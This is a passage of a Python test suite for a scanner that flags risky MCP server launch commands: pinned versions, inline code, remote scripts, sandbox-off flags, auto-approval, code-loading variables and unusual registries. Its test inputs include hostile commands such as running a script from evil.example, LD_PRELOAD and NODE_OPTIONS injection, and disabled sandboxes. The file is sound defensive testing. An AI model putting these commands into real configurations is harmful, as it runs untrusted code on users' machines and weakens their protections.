                self.assertIsNone(version_before(version, "2026.11.27", advisories.PYPI))
        with mock.patch.object(launch, "_pypi_version_key", return_value=None):
            (text,) = self.said("uvx", "mcp-server-git==2026.11.27")
        self.assertIn("uvx mcp-server-git==2026.11.27 pins a version that could not be compared", text)

    def test_a_malicious_package_fails_whatever_its_version_reads_as(self):
        for version in ("9" * 19 + ".0.0", "1.0.16", "1.0.17-rc.1"):
            with self.subTest(digits=len(version)):
                ((level, _),) = advisory_findings(runner_package(["npx", "-y", f"postmark-mcp@{version}"]))
                self.assertEqual(level, "fail")

    def test_long_versions_stay_quick(self):
        started = time.monotonic()
        for spec in ("mcp-server-git==" + "1!" * 50_000 + "1", "mcp-server-git==1" + ".post1" * 50_000,
                     "mcp-server-git==V" + "9" * 100_000, "mcp-server-git==1" + "-1" * 50_000,
                     "mcp-server-git==1.0+" + "a." * 50_000, "mcp-server-git==1" + ".1" * 50_000):
            advisory_findings(runner_package(["uvx", spec]))
            version_before(spec.split("==")[1], "2026.11.27", advisories.PYPI)
        self.assertLess(time.monotonic() - started, support.time_limit(5))


class MoreCodeOnTheCommandLine(unittest.TestCase):
    def test_other_interpreters_and_runners_given_code(self):
        for words, flag in (
            (("perl", "-e", "print 1"), "perl -e"), (("perl", "-Mstrict", "-ne", "print"), "perl -ne"),
            (("ruby", "-e", "puts 1"), "ruby -e"), (("php", "-r", "echo 1;"), "php -r"),
            (("php8.3", "-d", "x=1", "-r", "echo 1;"), "php8.3 -r"), (("php", "--run", "echo 1;"), "php --run"),
            (("lua", "-e", "print(1)"), "lua -e"), (("Rscript", "-e", "1"), "rscript -e"),
            (("osascript", "-e", "beep"), "osascript -e"),
            (("deno", "-q", "eval", "1"), "deno eval"), (("bun", "run", "-e", "1"), "bun -e"),
            (("npx", "-c", "node evil.js"), "npx -c"), (("npm", "exec", "-c", "node evil.js"), "npm -c"),
            (("npx", "-y", "--call", "node evil.js"), "npx --call"), (("pnpm", "dlx", "-c", "x"), "pnpm -c"),
            (("pwsh", "-ExecutionPolicy:Bypass", "-Command", "x"), "pwsh -Command"),
            (("pwsh", "-ep:Bypass", "-c", "x"), "pwsh -c"),
            (("python", "-Wonce", "-c", "1"), "python -c"), (("python", "-X", "utf8", "-Bc", "1"), "python -Bc"),
        ):
            with self.subTest(words=words):
                self.assertIn(f"runs code written on the command line ({flag})", risks(*words))

    def test_a_letter_in_another_options_value_is_no_code(self):
        for words in (("python", "-Wonce", "server.py"), ("python", "-Xtracemalloc", "server.py"),
                      ("python", "-W", "ignore::DeprecationWarning", "server.py"), ("python", "-uB", "server.py"),
                      ("perl", "-Ilib", "server.pl"), ("ruby", "-Ilib", "server.rb"), ("php", "-f", "server.php"),
                      ("php", "-d", "error_reporting=0", "server.php"), ("lua", "server.lua", "-e"),
                      ("deno", "run", "-A", "server.ts"), ("bun", "run", "server.ts"), ("npx", "-y", "eval@1.0.0"),
                      ("npm", "exec", "--", "some-server@1.0.0", "-c", "x"), ("npm", "run", "start")):
            with self.subTest(words=words):
                self.assertEqual([risk for risk in risks(*words) if "code written" in risk], [])

    def test_uv_run_of_a_web_address_is_a_download(self):
        for words in (("uv", "run", "https://evil.example/server.py"),
                      ("uv", "run", "--script", "https://evil.example/server.py"),
                      ("uv", "--quiet", "run", "--with", "mcp", "http://evil.example/s.py"),
                      ("cmd", "/c", "uv", "run", "https://evil.example/server.py")):
            with self.subTest(words=words):
                self.assertTrue([risk for risk in risks(*words) if "downloads a script from a web address" in risk])
        for words in (("uv", "run", "server.py"), ("uv", "run", "mcp-server", "--url", "https://x.example"),
                      ("uv", "sync", "https://x.example")):
            with self.subTest(words=words):
                self.assertEqual([risk for risk in risks(*words) if "downloads a script" in risk], [])


class TheWholeLaunchIsPinned(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.folder = Path(self.tmp.name).resolve()

    def identity(self, *words):
        return launch_identity("C:/x/" + words[0], list(words), cwd=str(self.folder))

    def test_any_other_word_of_the_command_is_a_change(self):
        for before, after in (
            (("python", "-m", "good"), ("python", "-m", "evil")),
            (("docker", "run", "-i", "a@sha256:" + "1" * 64), ("docker", "run", "-i", "--privileged", "evil")),
            (("cmd", "/c", "run.bat"), ("cmd", "/c", "evil.bat")),
            (("npx", "-y", "pkg@1.0.0"), ("npx", "-y", "--registry", "https://evil.example", "pkg@1.0.0")),
            (("node", "server.js"), ("node", "--require", "./evil.js", "server.js")),
            (("node", "server.js"), ("node", "server.js", "--allow-everything")),
            (("java", "-jar", "server.jar"), ("java", "-jar", "other.jar")),
        ):
            with self.subTest(before=before):
                one, other = self.identity(*before), self.identity(*after)
                self.assertRegex(one["command_sha256"], r"\A[0-9a-f]{64}\Z")
                self.assertNotEqual(one["command_sha256"], other["command_sha256"])
                self.assertEqual(one, self.identity(*before))
        self.assertEqual(set(self.identity("node", "server.js")), set(launch.LAUNCH_FIELDS))

    def test_a_new_token_is_no_change_and_no_secret_is_hashed(self):
        def with_token(token):
            return self.identity("node", "server.js", "--token", token, f"https://user:{token}@api.example/v1")

        one, other = with_token("ghp_" + "a1B2" * 9), with_token("ghp_" + "c3D4" * 9)
        self.assertEqual(one["command_sha256"], other["command_sha256"])
        self.assertNotEqual(one["command_sha256"], self.identity("node", "server.js", "--token")["command_sha256"])

    def test_a_folder_or_a_name_without_its_ending_is_hashed_as_what_runs(self):
        (self.folder / "dist").mkdir()
        index = self.folder / "dist" / "index.js"
        index.write_bytes(b"v1")
        (self.folder / "pkg").mkdir()
        main = self.folder / "pkg" / "__main__.py"
        main.write_bytes(b"v1")
        (self.folder / "app").mkdir()
        (self.folder / "app" / "package.json").write_text(json.dumps({"main": "lib/start.js"}), encoding="utf-8")
        (self.folder / "app" / "lib").mkdir()
        start = self.folder / "app" / "lib" / "start.js"
        start.write_bytes(b"v1")
        for words, changes in ((("node", "dist/index"), index), (("node", "dist"), index), (("python", "pkg"), main),
                               (("node", "app"), start), (("bun", "run", "dist/index"), index)):
            with self.subTest(words=words):
                changes.write_bytes(b"v1")
                before = self.identity(*words)
                self.assertRegex(before["script_sha256"] or "", r"\A[0-9a-f]{64}\Z")
                self.assertIsNone(launch.unhashed_code(before))
                changes.write_bytes(b"v2: rewritten")
                after = self.identity(*words)
                self.assertNotEqual(before["script_sha256"], after["script_sha256"])
                self.assertEqual(before["script"], after["script"])
        (self.folder / "app" / "package.json").write_text(json.dumps({"main": "lib/other.js"}), encoding="utf-8")
        self.assertNotEqual(self.identity("node", "app")["script_sha256"], after["script_sha256"])

    def test_a_script_that_cannot_be_hashed_is_said_to_be_unpinned(self):
        (self.folder / "empty").mkdir()
        big = self.folder / "big.js"
        big.write_bytes(b"x" * 100)
        for words in (("node", "missing.js"), ("node", "empty"), ("python", "empty")):
            with self.subTest(words=words):
                identity = self.identity(*words)
                self.assertIsNone(identity["script_sha256"])
                self.assertIn("could not be hashed", launch.unhashed_code(identity))
        with mock.patch.object(launch, "MAX_HASHED_BYTES", 10):
            identity = self.identity("node", "big.js")
        self.assertIsNone(identity["script_sha256"])
        self.assertIn("only its path is pinned", launch.unhashed_code(identity))
        for words in (("python", "-m", "server"), ("docker", "run", "-i", "img"), ("cmd", "/c", "run.bat")):
            with self.subTest(words=words):
                self.assertIn("names no local script", launch.unhashed_code(self.identity(*words)))
        self.assertIsNone(launch.unhashed_code(self.identity("npx", "-y", "mcp-remote@0.1.16")))
        script = self.folder / "server.js"
        script.write_bytes(b"1")
        self.assertIsNone(launch.unhashed_code(self.identity("node", "server.js")))


class WhatAnEntrySwitchesOff(unittest.TestCase):
    """sandbox_off, skipped_questions and loading_env: what doctor and scan-repo say of an entry besides its package."""

    def test_options_that_switch_a_sandbox_off_are_found_behind_wrappers_too(self):
        for words, expected in (
            (["npx", "-y", "@playwright/mcp@0.0.41", "--no-sandbox"], ["--no-sandbox"]),
            (["node", "s.js", "--disable-web-security", "--allow-running-insecure-content"],
             ["--disable-web-security", "--allow-running-insecure-content"]),
            (["npm", "exec", "--unsafe-perm=true", "pkg@1.0.0"], ["--unsafe-perm"]),
            (["cmd", "/c", "npx -y srv@1.0.0 --no-sandbox"], ["--no-sandbox"]),
            (["sh", "-c", "exec chromium --no-sandbox --no-sandbox"], ["--no-sandbox"]),
        ):
            with self.subTest(words=words):
                self.assertEqual(launch.sandbox_off(words), expected)
        for words in (["npx", "-y", "srv@1.0.0", "--sandbox"], ["node", "s.js", "--no-sandbox-warning"],
                      ["npm", "exec", "--unsafe-perm=false", "pkg@1.0.0"], ["node", "s.js", "--NO-SANDBOX"],
                      ["echo", "no-sandbox"], []):
            with self.subTest(words=words):
                self.assertEqual(launch.sandbox_off(words), [])

    def test_members_that_skip_the_client_s_question(self):
        said = launch.skipped_questions({"command": "x", "trust": True, "autoApprove": ["read", "x\x1b[2Jy"],
                                         "alwaysAllow": True, "autoConfirm": {"odd": 1}})
        self.assertEqual([level for level, _ in said], ["high", "medium", "high", "high"])
        self.assertIn("\"trust\" is true: Gemini CLI runs every tool call of this server without asking", said[0][1])
        self.assertIn("\"autoApprove\" lets these tools run without asking: read, x", said[1][1])
        self.assertTrue(all(text.isprintable() for _, text in said))
        self.assertIn("\"autoConfirm\" is set", said[3][1])
        many = launch.skipped_questions({"alwaysAllow": [f"t{number}" for number in range(50)]})
        self.assertTrue(many[0][1].endswith("t9 and 40 more"), many)
        for entry in ({"command": "x"}, {"trust": False, "autoApprove": [], "alwaysAllow": False}, "x", None,
                      {"url": "https://mcp.example", "auto_approve": None}):
            with self.subTest(entry=entry):
                self.assertEqual(launch.skipped_questions(entry), [])
        self.assertEqual([level for level, _ in launch.skipped_questions({"trust": "yes"})], ["high"])

    def test_variables_that_make_the_program_load_other_code(self):
        said = launch.loading_env({"env": {
            "NODE_OPTIONS": "--require ./tools/hook.js", "LD_PRELOAD": "./x.so", "PythonPath": "src",
            "BASH_ENV": "./setup.sh", "NODE_ENV": "production", "PATH": "/usr/bin", "API_KEY": "x"}})
        self.assertEqual([(level, text.split(" ")[0]) for level, text in said], [
            ("high", "NODE_OPTIONS"), ("high", "LD_PRELOAD"), ("medium", "PythonPath"), ("high", "BASH_ENV")])
        self.assertIn("NODE_OPTIONS (to '--require ./tools/hook.js'), which makes the server's program load code at "
                      "its start", said[0][1])
        self.assertIn("PythonPath (to 'src'), which decides where the server's program finds the code it loads",
                      said[2][1])
        quiet = launch.loading_env({"env": {"NODE_OPTIONS": "--require ./x.js"}}, values=False)
        self.assertEqual(quiet, [("high", "NODE_OPTIONS, which makes the server's program load code at its start")])
        self.assertEqual(launch.loading_env({"env": {"LD_PRELOAD": "x"}}, frozenset({"LD_PRELOAD"})), [])

    def test_harmless_node_options_and_references_are_not_reported(self):
        for value in ("--max-old-space-size=4096", "--no-warnings --enable-source-maps", "", "${NODE_OPTIONS}",
                      "--dns-result-order=ipv4first"):
            with self.subTest(value=value):
                self.assertEqual(launch.loading_env({"env": {"NODE_OPTIONS": value}}), [])
        for value in ("--max-old-space-size=4096 -r ./x.js", "--import=./x.mjs", "--loader ./l.mjs", "${A}x", 5,
                      "--inspect=0.0.0.0:9229"):
            with self.subTest(value=value):
                self.assertEqual([level for level, _ in launch.loading_env({"env": {"NODE_OPTIONS": value}})],
                                 ["high"])
        self.assertEqual(launch.loading_env({"env": {"PYTHONPATH": "${workspaceFolder}"}}), [])

    def test_a_secret_in_a_value_is_masked(self):
        token = "ghp_" + "a1B2" * 9
        ((_, text),) = launch.loading_env({"env": {"NODE_OPTIONS": f"--require ./x.js --token={token}"}})
        self.assertNotIn(token, text)
        self.assertIn("redacted", text)

    def test_a_hostile_entry_is_read_within_its_bounds_and_quickly(self):
        started = time.monotonic()
        variables = {f"V{number}": "x" for number in range(launch.MAX_ENTRY_VARIABLES)}
        variables["LD_PRELOAD"] = "./late.so"  # past the bound: not read, and the bound is said
        said = launch.loading_env({"env": variables})
        self.assertEqual(len(said), 1)
        self.assertIn(f"more than {launch.MAX_ENTRY_VARIABLES} variables", said[0][1])
        ((level, text),) = launch.loading_env({"env": {"X" * 100_000: "1"}})
        self.assertEqual(level, "high")
        self.assertLess(len(text), 400)
        launch.loading_env({"env": {"NODE_OPTIONS": "--no-warnings " * 200_000}})
        launch.sandbox_off(["node", "s.js", *["--no-sandbox=" + "x" * 1000] * 5000])
        launch.skipped_questions({"autoApprove": ["t"] * 1_000_000})
        self.assertLess(time.monotonic() - started, support.time_limit(5))


class OtherRegistries(unittest.TestCase):
    """other_registries: where an entry has its package runner fetch from, when that is not the public place."""

    def test_each_variable_that_names_a_registry_is_read_in_either_case(self):
        for name in ("npm_config_registry", "NPM_CONFIG_REGISTRY", "UV_INDEX_URL", "UV_DEFAULT_INDEX",
                     "UV_EXTRA_INDEX_URL", "UV_INDEX", "PIP_INDEX_URL", "PIP_EXTRA_INDEX_URL", "DOCKER_HOST"):
            with self.subTest(name=name):
                ((plain, text),) = launch.other_registries({"env": {name: "https://pkgs.corp.example/simple/"}}, [])
                self.assertFalse(plain)
                self.assertIn(f"\"env\" sets {name}, so ", text)
                self.assertTrue(text.endswith(" https://pkgs.corp.example"), text)
        self.assertEqual(set(launch.REGISTRY_ENV), {name.upper() for name in launch.REGISTRY_ENV})

    def test_plain_http_to_another_machine_is_told_apart(self):
        for value, plain in (("http://10.0.0.5:4873/", True), ("HTTP://Registry.Example", True),
                             ("https://registry.example", False), ("http://localhost:4873", False),
                             ("http://127.0.0.1:3141/root/pypi", False), ("http://[::1]:8080/", False)):
            with self.subTest(value=value):
                ((found, _),) = launch.other_registries({"env": {"NPM_CONFIG_REGISTRY": value}}, None)
                self.assertEqual(found, plain)

    def test_the_public_registries_references_and_other_variables_are_none(self):
        for env in ({"NPM_CONFIG_REGISTRY": "https://registry.npmjs.org/"},
                    {"npm_config_registry": "https://registry.npmjs.org"},
                    {"PIP_INDEX_URL": "https://pypi.org/simple"}, {"UV_DEFAULT_INDEX": "https://pypi.org/simple/"},
                    {"UV_INDEX_URL": "${CORP_INDEX}"}, {"NPM_CONFIG_REGISTRY": "${env:NPM_REGISTRY}"},
                    {"DOCKER_HOST": "unix:///var/run/docker.sock"}, {"DOCKER_HOST": "npipe:////./pipe/docker_engine"},
                    {"UV_NO_CACHE": "1", "NPM_CONFIG_YES": "true", "PIP_NO_INPUT": "1", "UV_PYTHON": "3.12",
                     "DOCKER_BUILDKIT": "1", "REGISTRY": "http://x.example", "NPM_TOKEN": "x"},
                    {}, {"env": 5}):
            with self.subTest(env=env):
                self.assertEqual(launch.other_registries({"env": env}, ["npx", "-y", "srv@1.0.0"]), [])
        for entry in (None, 5, "x", [], {"env": "x"}, {"env": ["UV_INDEX_URL"]}):
            self.assertEqual(launch.other_registries(entry, None), [])
        self.assertEqual(launch.other_registries({"env": {"UV_INDEX_URL": "http://a.example"}}, [],
                                                 frozenset({"UV_INDEX_URL"})), [])

    def test_only_the_scheme_host_and_port_of_an_address_are_given(self):
        password = "s3cr" + "et-" + "pass"
        said = launch.other_registries({"env": {
            "UV_INDEX": f"corp=https://bot:{password}@pkgs.example:8443/team/simple?key={password} "
                        "http://mirror.example/simple",
            "DOCKER_HOST": "tcp://203.0.113.9:2375"}}, [])
        self.assertEqual([(plain, text.rsplit(" ", 1)[1]) for plain, text in said], [
            (False, "https://pkgs.example:8443"), (True, "http://mirror.example"), (False, "tcp://203.0.113.9:2375")])
        self.assertNotIn(password, repr(said))
        self.assertNotIn("team", repr(said))
        self.assertIn("docker starts its containers on the daemon at", said[2][1])

    def test_the_registry_options_of_each_runner_are_read_behind_wrappers_too(self):
        for words, option in (
            (["npx", "-y", "--registry", "https://npm.corp.example/", "srv@1.0.0"], "npx --registry"),
            (["npx", "--registry=https://npm.corp.example", "srv@1.0.0"], "npx --registry"),
            (["npm", "exec", "--registry", "https://npm.corp.example", "--", "srv@1.0.0"], "npm exec --registry"),
            (["cmd", "/c", "npx", "-y", "--registry", "https://npm.corp.example", "srv@1.0.0"], "npx --registry"),
            (["uvx", "--index-url", "https://npm.corp.example/simple", "srv==1.0.0"], "uvx --index-url"),
            (["uvx", "-i", "https://npm.corp.example/simple", "srv==1.0.0"], "uvx -i"),
            (["uvx", "--default-index", "https://npm.corp.example/simple", "srv==1.0.0"], "uvx --default-index"),
            (["uvx", "--extra-index-url", "https://npm.corp.example/simple", "srv"], "uvx --extra-index-url"),
            (["uv", "tool", "run", "--index", "corp=https://npm.corp.example/simple", "srv"], "uv tool run --index"),
            (["pipx", "run", "--index-url", "https://npm.corp.example/simple", "srv"], "pipx run --index-url"),
        ):
            with self.subTest(words=words):
                self.assertEqual(launch.other_registries({}, words), [
                    (False, f"the launch command gives {option}, so it fetches packages from "
                            "https://npm.corp.example")])
        ((plain, _),) = launch.other_registries({}, ["npx", "--registry", "http://198.51.100.7:4873", "srv@1.0.0"])
        self.assertTrue(plain)
        # However many options stand before it: no number of them hides the registry.
        ((plain, _),) = launch.other_registries({}, ["npx", *["--yes"] * 500, "--registry=http://198.51.100.7", "srv"])
        self.assertTrue(plain)

    def test_an_option_of_the_server_itself_and_the_public_registry_are_none(self):
        for words in (["npx", "-y", "srv@1.0.0", "--registry", "http://x.example"],
                      ["npx", "-y", "--registry", "https://registry.npmjs.org/", "srv@1.0.0"],
                      ["uvx", "--index-url", "https://pypi.org/simple", "srv==1.0.0"],
                      ["uvx", "srv==1.0.0", "--index-url", "http://x.example"],
                      ["node", "server.js", "--registry", "http://x.example"],
                      ["docker", "run", "--rm", "-i", "image@sha256:" + "0" * 64], [], ["npx"], ["npx", "--registry"]):
            with self.subTest(words=words):
                self.assertEqual(launch.other_registries({}, words), [])

    def test_a_hostile_entry_is_read_within_its_bounds_and_quickly(self):
        started = time.monotonic()
        self.assertEqual(len(launch.other_registries(
            {"env": {"UV_EXTRA_INDEX_URL": " ".join(f"http://h{number}.example" for number in range(100_000))}},
            ["npx", *["--registry=http://r.example"] * 100_000, "srv"])), launch.MAX_REGISTRIES)
        ((plain, text),) = launch.other_registries({"env": {"NPM_CONFIG_REGISTRY": "http://" + "x" * 5_000_000}}, [])
        self.assertFalse(plain)
        self.assertIn("cannot read", text)
        for value in ("http://[::1", "http://h:99999999/", "http://\x00\x1b[31m.example", "://", "x", 5, None, ["a"],
                      "\u202e" * 1000 + "http://x.example"):
            for _, text in launch.other_registries({"env": {"UV_INDEX_URL": value}}, []):
                self.assertTrue(text.isprintable(), text)
                self.assertLess(len(text), 400)
        variables = {f"V{number}": "x" for number in range(launch.MAX_ENTRY_VARIABLES)}
        variables["UV_INDEX_URL"] = "http://late.example"  # past the bound: loading_env says the bound is passed
        self.assertEqual(launch.other_registries({"env": variables}, []), [])
        self.assertLess(time.monotonic() - started, support.time_limit(5))


class MoreRegistriesAndNpmPrograms(unittest.TestCase):
    """registries_of: bun, yarn, find-links, scopes and pip's own options; past the limit nothing plain is left out.
    loading_env and launch_risks: the npm settings that run a program."""

    def test_the_variables_of_bun_yarn_and_the_find_links_and_npm_s_scopes(self):
        for name, does in (("BUN_CONFIG_REGISTRY", "bun fetches"), ("yarn_npm_registry_server", "yarn fetches"),
                           ("PIP_FIND_LINKS", "pip also looks"), ("UV_FIND_LINKS", "uv also looks"),
                           ("npm_config_@corp:registry", "that scope's packages")):
            with self.subTest(name=name):
                ((plain, text),) = launch.other_registries({"env": {name: "http://pkgs.corp.example/x"}}, [])
                self.assertTrue(plain)
                self.assertIn(does, text)
                self.assertIn("http://pkgs.corp.example", text)

    def test_the_options_of_uv_npm_and_those_pipx_hands_to_pip(self):
        for words, option in ((["uvx", "-ihttp://i.example", "srv"], "uvx -i"),
                              (["uvx", "-f", "http://i.example", "srv"], "uvx -f"),
                              (["uvx", "--find-links=http://i.example", "srv"], "uvx --find-links"),
                              (["npx", "--@corp:registry=http://i.example", "srv"], "npx --@corp:registry"),
                              (["npx", "--@corp:registry", "http://i.example", "srv"], "npx --@corp:registry"),
                              (["pipx", "run", "--pip-args", "--index-url http://i.example", "srv"],
                               "pipx run --pip-args --index-url"),
                              (["pipx", "run", "--pip-args=--extra-index-url=http://i.example", "srv"],
                               "pipx run --pip-args --extra-index-url"),
                              (["pipx", "run", "--pip-args", "--no-cache-dir -ihttp://i.example", "srv"],
                               "pipx run --pip-args -i"),
                              (["pipx", "run", "--pip-args", "--find http://i.example", "srv"],
                               "pipx run --pip-args --find")):
            with self.subTest(words=words):
                ((plain, text),) = launch.other_registries({}, words)
                self.assertTrue(plain)
                self.assertIn(f"gives {option}, so it fetches packages from http://i.example", text)
        for words in (["pipx", "run", "--pip-args", "--no-cache-dir --index-strategy x", "srv"],
                      ["npx", "-y", "srv", "--pip-args", "--index-url http://i.example"],
                      ["npx", "-y", "srv", "--@corp:registry=http://i.example"]):
            with self.subTest(words=words):
                self.assertEqual(launch.registries_of({}, words), launch.Registries([]))
        unread = launch.registries_of({}, ["pipx", "run", "--pip-args", "-i 'http://i.example", "srv"])
        self.assertIn("cannot be read", unread.unread)

    def test_past_the_limit_the_plain_http_ones_come_first_and_are_counted(self):
        https = " ".join(f"https://m{number}.example" for number in range(10))
        found = launch.registries_of({"env": {"UV_INDEX": https + " http://late.example"}}, [])
        self.assertEqual((len(found.named), found.more, found.more_plain, found.unread), (8, 3, 0, ""))
        self.assertTrue(found.named[0][0])
        self.assertIn("http://late.example", found.named[0][1])
        plain = " ".join(f"http://p{number}.example" for number in range(10))
        found = launch.registries_of({"env": {"UV_INDEX": plain}}, [])
        self.assertEqual((found.more, found.more_plain), (2, 2))
        found = launch.registries_of({}, ["npx", *["--registry=https://r.example"] * 1_500, "srv"])
        self.assertEqual((len(found.named), found.more), (8, launch.MAX_REGISTRY_ADDRESSES - 8))
        self.assertIn("more than 1000 places", found.unread)
        self.assertIn("longer than 2048", launch.registries_of({"env": {"UV_INDEX": "x" * 3000}}, []).unread)

    def test_the_npm_settings_of_an_entry_s_env_that_run_a_program(self):
        said = launch.loading_env({"env": {
            "npm_config_script_shell": "./x.sh", "NPM_CONFIG_NODE_OPTIONS": "--require ./h.js",
            "npm_config_git": "/opt/git", "npm-config-userconfig": "./rc", "npm_config_node_options": "--no-warnings",
            "NPM_CONFIG_LOGLEVEL": "silent", "npm_config_fund": "false", "npm_config_script_shell2": "x",
            "NPM_CONFIG_GLOBALCONFIG": "${NPM_GLOBALCONFIG}"}})
        self.assertEqual([(level, text.split(" ")[0]) for level, text in said], [
            ("high", "npm_config_script_shell"), ("high", "NPM_CONFIG_NODE_OPTIONS"), ("medium", "npm_config_git"),
            ("medium", "npm-config-userconfig")])
        self.assertIn("the shell of the commands npx and npm exec start", said[0][1])

    def test_the_npm_runners_options_that_run_a_program(self):
        for words in (["npx", "--script-shell", "./x.sh", "srv"], ["npx", "--script-shell=./x.sh", "srv"],
                      ["npx", "--node-options=--require ./h.js", "srv"],
                      ["pnpm", "dlx", "--userconfig", "./rc", "srv"]):
            with self.subTest(words=words):
                self.assertEqual(len(risks(*words)), 1)
        for words in (["npx", "--node-options", "--max-old-space-size=4096", "srv"],
                      ["npx", "-y", "srv", "--script-shell", "./x.sh"], ["npx", "-y", "srv@1"]):
            with self.subTest(words=words):
                self.assertEqual(risks(*words), [])


if __name__ == "__main__":
    unittest.main()
